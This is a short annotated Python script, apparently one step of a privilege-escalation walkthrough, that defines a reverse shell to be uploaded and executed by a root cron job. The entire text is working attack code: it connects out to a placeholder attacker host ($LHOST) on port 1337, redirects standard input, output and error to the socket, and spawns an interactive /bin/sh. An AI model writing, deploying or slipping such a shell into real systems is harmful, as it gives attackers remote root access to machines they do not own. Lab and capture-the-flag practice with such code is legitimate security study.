# What it does: define a standard Python reverse shell.
# Why here: create a malicious script to be uploaded and executed by the root cron job.
import socket,subprocess,os
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("$LHOST", 1337))
[os.dup2(s.fileno(), f) for f in (0, 1, 2)]
subprocess.call(["/bin/sh", "-i"])
